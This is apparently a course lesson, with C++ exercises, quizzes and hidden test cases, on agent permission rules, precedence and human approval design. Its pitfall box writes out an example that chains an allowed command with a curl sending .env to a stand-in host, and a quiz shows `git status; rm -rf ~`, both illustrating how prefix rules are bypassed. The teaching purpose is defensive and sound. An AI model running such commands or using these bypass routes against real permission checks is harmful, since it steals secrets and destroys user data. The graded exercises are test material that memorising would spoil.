---
title: Permissions and Human Approval
summary: Least privilege for agents, allow/ask/deny rules with tool specifiers and patterns, the two common precedence models, compound-command pitfalls, and designing human-in-the-loop approvals people don't rubber-stamp.
---

The previous lesson's conclusion was that you must assume the model will sometimes try to do the wrong
thing. The **permission system** is where you decide, in code, what it is actually able to do.

## Least privilege

Give each agent the smallest set of capabilities its job needs, along every axis:

- **Tools**: a reviewer gets `Read`, `Grep` and `Glob`; it doesn't get `Edit` or `Bash`.
- **Scope**: an API token that can read issues but not delete repositories; a database user with `SELECT`
  only; a filesystem confined to the project directory.
- **Network**: an allowlist of hosts instead of the open internet (next lesson).
- **Time**: grants that expire at the end of the session instead of "always".

Least privilege turns "the model was tricked into deleting the repo" from a disaster into an error
message.

## Allow, ask, deny

Each tool call gets one of three decisions: **allow** (run it), **ask** (pause for a human) or **deny** (don't
run it; tell the model why). Decisions come from **rules**, and when no rule matches, a **default** applies,
which should be `ask` (or `deny`) for anything consequential: fail closed, not open.

Rules usually name a tool and optionally a **specifier** that narrows which calls they match. Claude Code's
syntax is a good model:

| Rule | Matches |
| --- | --- |
| `Edit` | every call to `Edit` |
| `Bash(npm run test:*)` | shell commands starting with `npm run test` |
| `Bash(git status)` | exactly that command |
| `Read(./src/**)` | reads of any file under `src/` |
| `WebFetch(domain:docs.example.com)` | fetches from that host |

```json
{"permissions": {"allow": ["Bash(npm run test:*)", "Read(./src/**)"],
                 "ask":   ["Bash(git push:*)"],
                 "deny":  ["Read(./.env)", "Bash(curl:*)"]}}
```

## Precedence: which rule wins?

When several rules match one call, there are two common models:

**Action priority** (Claude Code uses this): **deny beats ask beats allow**, regardless of how specific the
rules are. It is simple and safe: no allow rule, however broad or carelessly added, can override a deny. The
cost is that you can't carve an exception out of a deny (`deny Read(./secrets/**)` but allow one public file
in there); you restructure the directories instead.

**Most specific wins**: the rule whose pattern is most specific decides, with ties broken by deny > ask >
allow. Firewalls and many access-control systems work like this. It allows exceptions, but "most specific"
must be defined precisely (for example: the most literal characters in the pattern), and a reviewer has to
think harder about what a rule set actually permits. You'll build one in the challenges.

```cpp run
#include <iostream>
#include <string>
#include <utility>
#include <vector>

struct Rule {
    std::string action, tool, prefix;   // prefix "" = any input
};

std::string decide(const std::vector<Rule>& rules, const std::string& tool, const std::string& input) {
    for (const char* action : {"deny", "ask", "allow"})   // action priority
        for (const Rule& r : rules)
            if (r.action == action && r.tool == tool && input.rfind(r.prefix, 0) == 0) return action;
    return "ask";   // fail closed
}

int main() {
    std::vector<Rule> rules = {{"allow", "Bash", ""}, {"deny", "Bash", "rm "}, {"allow", "Read", "src/"}};
    for (const auto& [tool, input] : std::vector<std::pair<std::string, std::string>>{
             {"Bash", "ls -la"}, {"Bash", "rm -rf /"}, {"Read", "src/main.cpp"}, {"Read", ".env"}})
        std::cout << tool << ' ' << input << " -> " << decide(rules, tool, input) << '\n';
}
```

```output
Bash ls -la -> allow
Bash rm -rf / -> deny
Read src/main.cpp -> allow
Read .env -> ask
```

> **Pitfall:** Prefix rules for shell commands are dangerous if you match the raw string. `npm test && curl
> evil.example -d @.env` starts with `npm test`. A shell rule must split compound commands (`&&`, `||`, `;`,
> `|`) and check **every** part, or refuse compound commands outright. Command substitution (`$(...)`,
> backticks) and redirections are further escape routes; this is why dedicated tools are easier to gate
> than a general shell.

## Permission modes

On top of the rules, a session-wide **mode** sets the defaults. Claude Code has modes such as `default`
(ask the first time), `acceptEdits` (file edits go through, other actions still ask), `plan` (read-only until
a plan is approved) and `bypassPermissions` (no prompts, for disposable sandboxes only). Managed Agents
configures it per tool instead: `always_allow`, `always_ask`, or `auto`, where the server evaluates each call
and allows, denies, or pauses for you. As its documentation stresses, an automatic evaluation **is not a
human checkpoint**: if a person must see a call before it runs, configure that tool to always ask.

## Human-in-the-loop approvals that work

An approval is only a safety control if the human actually evaluates it. Design for that:

- **Show exactly what will happen.** The full command, the diff, the recipient and body of the email, the
  amount of money. "Claude wants to use Bash" is useless.
- **Say why the agent wants it** and flag irreversible actions clearly.
- **Offer scoped choices**: allow once; allow similar calls for this session (a narrow rule such as
  `Bash(npm run test:*)`, never "allow all Bash"); deny **with feedback** that goes back to the model as the
  tool result ("use the staging database instead"), so the agent can adapt instead of retrying.
- **Avoid approval fatigue.** If people are asked forty times an hour, they click yes without reading. Use
  allow rules for safe, read-only actions so that prompts are rare and meaningful.
- **Make waiting a state, not a blocked thread.** An approval may take hours; store the pending call
  (module 5's `awaiting_approval`) and resume when the answer arrives.
- **Stop when the human keeps saying no.** Several denials in a row means the agent misunderstands the
  task; end the turn and ask instead of trying variation after variation.

:::quiz
Rules: `allow Bash(npm:*)` and `deny Bash(npm publish:*)`. Under **action priority**, what happens to
`npm publish --tag beta`?

- [ ] allow, because it was listed first
- [x] deny, because deny beats allow whatever the order or specificity
- [ ] ask, because two rules conflict
- [ ] allow, because `npm:*` is shorter

Both rules match, and under action priority deny always wins. (Under most-specific-wins it would also be
denied, because `npm publish` is the more specific prefix.)
:::

:::quiz
An agent's allow list contains `Bash(git status:*)`. Which command shows why naive prefix matching is unsafe?

- [ ] `git status`
- [ ] `git status --short`
- [x] `git status; rm -rf ~`
- [ ] `git log`

The compound command starts with the allowed prefix, but its second part is something nobody approved.
Every part of a compound command must be checked separately.
:::

:::exercise Parse permission rules {easy}
Parse Claude Code-style permission rule strings into their parts.

**Input:** one rule per line.

**Output:** one line per rule:

- `Tool` with no parentheses: `tool=Tool any`
- `Tool(SPEC)`: the tool name, then the specifier, classified:
  - `SPEC` ends with `:*`: `tool=T prefix="P"` (`P` is `SPEC` without the `:*`)
  - `SPEC` starts with `domain:`: `tool=T domain="D"`
  - `SPEC` contains `*` or `?`: `tool=T pattern="SPEC"`
  - otherwise: `tool=T exact="SPEC"`

  (checked in that order)
- `invalid: RULE` if the tool name is empty or contains characters other than ASCII letters, digits and
  `_`, if there is a `(` without a final `)`, or if the specifier is empty

```cpp starter
#include <iostream>
#include <string>

int main() {
    std::string rule;
    while (std::getline(std::cin, rule)) {
    }
}
```

```cpp solution
#include <cctype>
#include <iostream>
#include <string>

int main() {
    std::string rule;
    while (std::getline(std::cin, rule)) {
        if (rule.empty()) continue;
        auto open = rule.find('(');
        std::string tool = rule.substr(0, open);
        bool ok = !tool.empty();
        for (char c : tool) ok = ok && (std::isalnum(static_cast<unsigned char>(c)) || c == '_');
        std::string spec;
        if (open != std::string::npos) {
            ok = ok && rule.back() == ')' && rule.size() > open + 2;
            if (ok) spec = rule.substr(open + 1, rule.size() - open - 2);
        }
        if (!ok) {
            std::cout << "invalid: " << rule << '\n';
            continue;
        }
        std::cout << "tool=" << tool << ' ';
        if (open == std::string::npos) std::cout << "any";
        else if (spec.size() >= 2 && spec.compare(spec.size() - 2, 2, ":*") == 0) std::cout << "prefix=\"" << spec.substr(0, spec.size() - 2) << '"';
        else if (spec.rfind("domain:", 0) == 0) std::cout << "domain=\"" << spec.substr(7) << '"';
        else if (spec.find_first_of("*?") != std::string::npos) std::cout << "pattern=\"" << spec << '"';
        else std::cout << "exact=\"" << spec << '"';
        std::cout << '\n';
    }
}
```

```hint
Find the first `(`. Everything before it is the tool name; if there is one, the rule must end with `)` and
the specifier is what lies between them.
```

```stdin
Edit
Bash(npm run test:*)
Read(./src/**)
WebFetch(domain:docs.example.com)
Bash(git status)
```

```expected
tool=Edit any
tool=Bash prefix="npm run test"
tool=Read pattern="./src/**"
tool=WebFetch domain="docs.example.com"
tool=Bash exact="git status"
```

```stdin
Bash(npm run test:*
(foo)
Read()
Web Fetch
Glob(src/?.cpp)
Bash(:*)
mcp__github__create_issue
```

```expected hidden
invalid: Bash(npm run test:*
invalid: (foo)
invalid: Read()
invalid: Web Fetch
tool=Glob pattern="src/?.cpp"
tool=Bash prefix=""
tool=mcp__github__create_issue any
```
:::

:::exercise Deny-first rule engine {medium}
Evaluate tool calls against allow/ask/deny rules with action-priority precedence.

**Input:** the first line is `mode M` (`default`, `acceptEdits` or `plan`). Then rule lines
`allow|ask|deny RULE` (rule syntax as in the previous exercise, without spaces inside the rule except in
`Bash` specifiers), then call lines `call TOOL ARG`, where `ARG` is the rest of the line.

**Matching a rule against a call** (the tool names must be equal):

- no specifier: matches every call to the tool
- `Bash` prefix `P` (`:*`): `ARG` equals `P` or starts with `P` followed by a space
- `Bash` exact: `ARG` equals the specifier
- `domain:D`: `ARG` is a URL; its host (between `://` and the next `/`, `:` or the end) equals `D`
- any other specifier is a path glob matched against the whole `ARG`: `**` matches any run of characters
  (including `/`), `*` any run without `/`, `?` one character other than `/`

**Decision:** `deny` if any deny rule matches, else `ask` if any ask rule matches, else `allow` if any allow
rule matches. If no rule matches, the mode decides: `default` gives `ask`; `acceptEdits` gives `allow` for
`Edit` and `Write` and `ask` otherwise; `plan` gives `deny` for `Edit`, `Write` and `Bash` and `ask`
otherwise.

**Output:** `TOOL ARG -> DECISION (by RULE)` naming the first matching rule (in input order) of the deciding
kind, or `TOOL ARG -> DECISION (mode M)`.

```cpp starter
#include <iostream>
#include <string>

int main() {
    std::string line;
    while (std::getline(std::cin, line)) {
    }
}
```

```cpp solution
#include <iostream>
#include <sstream>
#include <string>
#include <vector>

struct Rule {
    std::string action, text, tool, spec;
    bool hasSpec = false;
};

bool globMatch(const std::string& p, std::size_t pi, const std::string& s, std::size_t si) {
    if (pi == p.size()) return si == s.size();
    if (p.compare(pi, 2, "**") == 0) {
        for (std::size_t k = si; k <= s.size(); ++k)
            if (globMatch(p, pi + 2, s, k)) return true;
        return false;
    }
    if (p[pi] == '*') {
        for (std::size_t k = si; k <= s.size(); ++k) {
            if (globMatch(p, pi + 1, s, k)) return true;
            if (k < s.size() && s[k] == '/') break;
        }
        return false;
    }
    if (si == s.size()) return false;
    if (p[pi] == '?') return s[si] != '/' && globMatch(p, pi + 1, s, si + 1);
    return p[pi] == s[si] && globMatch(p, pi + 1, s, si + 1);
}

std::string hostOf(const std::string& url) {
    auto start = url.find("://");
    if (start == std::string::npos) return "";
    start += 3;
    auto end = url.find_first_of("/:", start);
    return url.substr(start, end == std::string::npos ? std::string::npos : end - start);
}

bool matches(const Rule& r, const std::string& tool, const std::string& arg) {
    if (r.tool != tool) return false;
    if (!r.hasSpec) return true;
    const std::string& s = r.spec;
    if (s.size() >= 2 && s.compare(s.size() - 2, 2, ":*") == 0) {
        std::string p = s.substr(0, s.size() - 2);
        return arg == p || arg.rfind(p + " ", 0) == 0;
    }
    if (s.rfind("domain:", 0) == 0) return hostOf(arg) == s.substr(7);
    if (tool == "Bash") return arg == s;
    return globMatch(s, 0, arg, 0);
}

int main() {
    std::string line, mode = "default";
    std::vector<Rule> rules;
    while (std::getline(std::cin, line)) {
        std::istringstream in(line);
        std::string kind;
        if (!(in >> kind)) continue;
        if (kind == "mode") {
            in >> mode;
        } else if (kind == "allow" || kind == "ask" || kind == "deny") {
            Rule r;
            r.action = kind;
            std::getline(in >> std::ws, r.text);
            auto open = r.text.find('(');
            r.tool = r.text.substr(0, open);
            if (open != std::string::npos) {
                r.hasSpec = true;
                r.spec = r.text.substr(open + 1, r.text.size() - open - 2);
            }
            rules.push_back(r);
        } else if (kind == "call") {
            std::string tool, arg;
            in >> tool;
            std::getline(in >> std::ws, arg);
            std::string decision, by;
            for (const char* action : {"deny", "ask", "allow"}) {
                for (const Rule& r : rules)
                    if (r.action == action && matches(r, tool, arg)) {
                        decision = action;
                        by = "by " + r.text;
                        break;
                    }
                if (!decision.empty()) break;
            }
            if (decision.empty()) {
                bool edit = tool == "Edit" || tool == "Write";
                if (mode == "acceptEdits") decision = edit ? "allow" : "ask";
                else if (mode == "plan") decision = (edit || tool == "Bash") ? "deny" : "ask";
                else decision = "ask";
                by = "mode " + mode;
            }
            std::cout << tool << ' ' << arg << " -> " << decision << " (" << by << ")\n";
        }
    }
}
```

```hint
Write one `matches(rule, tool, arg)` function with a branch per specifier kind, then loop over the actions
in priority order (`deny`, `ask`, `allow`) and over the rules in input order.
```

```hint
For the path glob, a recursive matcher is simplest: at `**` try every possible length; at `*` do the same
but stop extending at a `/`.
```

```stdin
mode default
allow Bash(npm run test:*)
allow Read(src/**)
deny Read(src/secrets/*)
ask Bash(git push:*)
allow WebFetch(domain:docs.example.com)
call Bash npm run test --watch
call Bash npm run testing
call Read src/net/http.cpp
call Read src/secrets/key.pem
call Read src/secrets/deep/key.pem
call Bash git push origin main
call WebFetch https://docs.example.com/guide
call WebFetch https://docs.example.com.evil.net/
call Edit src/main.cpp
```

```expected
Bash npm run test --watch -> allow (by Bash(npm run test:*))
Bash npm run testing -> ask (mode default)
Read src/net/http.cpp -> allow (by Read(src/**))
Read src/secrets/key.pem -> deny (by Read(src/secrets/*))
Read src/secrets/deep/key.pem -> allow (by Read(src/**))
Bash git push origin main -> ask (by Bash(git push:*))
WebFetch https://docs.example.com/guide -> allow (by WebFetch(domain:docs.example.com))
WebFetch https://docs.example.com.evil.net/ -> ask (mode default)
Edit src/main.cpp -> ask (mode default)
```

```stdin
mode acceptEdits
deny Edit(**/*.lock)
allow Bash(ls)
call Edit src/main.cpp
call Edit deps/package.lock
call Write notes.txt
call Bash ls
call Bash ls -la
```

```expected
Edit src/main.cpp -> allow (mode acceptEdits)
Edit deps/package.lock -> deny (by Edit(**/*.lock))
Write notes.txt -> allow (mode acceptEdits)
Bash ls -> allow (by Bash(ls))
Bash ls -la -> ask (mode acceptEdits)
```

```stdin
mode plan
allow Bash(make:*)
ask Read
call Bash make
call Bash make test
call Bash rm -rf build
call Edit a.txt
call Read a?.txt
call Glob **/*.cpp
call WebFetch http://localhost:8080/x
```

```expected hidden
Bash make -> allow (by Bash(make:*))
Bash make test -> allow (by Bash(make:*))
Bash rm -rf build -> deny (mode plan)
Edit a.txt -> deny (mode plan)
Read a?.txt -> ask (by Read)
Glob **/*.cpp -> ask (mode plan)
WebFetch http://localhost:8080/x -> ask (mode plan)
```
:::

:::exercise Approval queue with session grants {medium}
Simulate the human side of permissions: calls that need approval wait for an answer, and an "always"
answer creates a narrow session grant.

**Input:** lines `call TOOL ARG...` and answer lines starting with `> `. An answer line belongs to the call
just before it. Rules:

- `Read`, `Glob` and `Grep` are read-only and always allowed: `TOOL ARG: allowed (read-only)`
- a call covered by a session grant (same tool, and the first word of `ARG` equals the grant's word):
  `TOOL ARG: allowed (session grant)`
- any other call needs approval, answered by the next line:
  - `> yes`: `TOOL ARG: approved once`
  - `> always`: `TOOL ARG: approved; granted TOOL(WORD:*) for this session`, where `WORD` is the first word
    of `ARG`
  - `> no FEEDBACK...`: `TOOL ARG: denied`, then `  -> to model: User denied this call: FEEDBACK` (or
    `User denied this call.` when there is no feedback)
  - if the next line is not an answer (or there is none), or the answer is anything else:
    `TOOL ARG: no answer, treated as denied`
- after **three denials in a row** (a "no answer" counts as a denial; any approval resets the count), print
  `stopping: 3 denials in a row` and ignore the rest of the input

**Output:** those lines, then `approved A, denied D, auto G` (`auto` counts read-only and session-grant
allows).

```cpp starter
#include <iostream>
#include <string>

int main() {
    std::string line;
    while (std::getline(std::cin, line)) {
    }
}
```

```cpp solution
#include <iostream>
#include <set>
#include <sstream>
#include <string>
#include <utility>
#include <vector>

int main() {
    std::vector<std::string> lines;
    for (std::string l; std::getline(std::cin, l);)
        if (!l.empty()) lines.push_back(l);
    std::set<std::pair<std::string, std::string>> grants;
    int approved = 0, denied = 0, autoAllowed = 0, streak = 0;
    for (std::size_t i = 0; i < lines.size(); ++i) {
        std::istringstream in(lines[i]);
        std::string cmd, tool, arg, first;
        if (!(in >> cmd) || cmd != "call") continue;
        in >> tool;
        std::getline(in >> std::ws, arg);
        std::istringstream(arg) >> first;
        std::string label = tool + " " + arg;
        if (tool == "Read" || tool == "Glob" || tool == "Grep") {
            std::cout << label << ": allowed (read-only)\n";
            ++autoAllowed;
            continue;
        }
        if (grants.count({tool, first})) {
            std::cout << label << ": allowed (session grant)\n";
            ++autoAllowed;
            continue;
        }
        bool hasAnswer = i + 1 < lines.size() && lines[i + 1].rfind("> ", 0) == 0;
        std::string answer = hasAnswer ? lines[++i].substr(2) : "";
        std::istringstream as(answer);
        std::string verb;
        as >> verb;
        if (hasAnswer && (verb == "yes" || verb == "always")) {
            ++approved;
            streak = 0;
            if (verb == "yes") {
                std::cout << label << ": approved once\n";
            } else {
                grants.insert({tool, first});
                std::cout << label << ": approved; granted " << tool << '(' << first << ":*) for this session\n";
            }
            continue;
        }
        ++denied;
        ++streak;
        if (hasAnswer && verb == "no") {
            std::string feedback;
            std::getline(as >> std::ws, feedback);
            std::cout << label << ": denied\n  -> to model: User denied this call"
                      << (feedback.empty() ? "." : ": " + feedback) << '\n';
        } else {
            std::cout << label << ": no answer, treated as denied\n";
        }
        if (streak == 3) {
            std::cout << "stopping: 3 denials in a row\n";
            break;
        }
    }
    std::cout << "approved " << approved << ", denied " << denied << ", auto " << autoAllowed << '\n';
}
```

```hint
Read all lines into a vector first; then "the next line" is simply `lines[i + 1]`, and consuming an answer
is `++i`.
```

```hint
Key the session grants on `(tool, first word)`. A grant for `Bash(npm:*)` must not cover `Edit npm.txt`.
```

```stdin
call Read src/main.cpp
call Bash npm install
> always
call Bash npm test
call Bash git push origin main
> no push to a branch and open a PR instead
call Edit src/main.cpp
> yes
call Edit src/http.cpp
> no
```

```expected
Read src/main.cpp: allowed (read-only)
Bash npm install: approved; granted Bash(npm:*) for this session
Bash npm test: allowed (session grant)
Bash git push origin main: denied
  -> to model: User denied this call: push to a branch and open a PR instead
Edit src/main.cpp: approved once
Edit src/http.cpp: denied
  -> to model: User denied this call.
approved 2, denied 2, auto 2
```

```stdin
call Bash rm -rf build
call Bash rm -rf dist
> maybe
call Write out.txt
> no
call Bash echo never reached
> yes
```

```expected hidden
Bash rm -rf build: no answer, treated as denied
Bash rm -rf dist: no answer, treated as denied
Write out.txt: denied
  -> to model: User denied this call.
stopping: 3 denials in a row
approved 0, denied 3, auto 0
```
:::
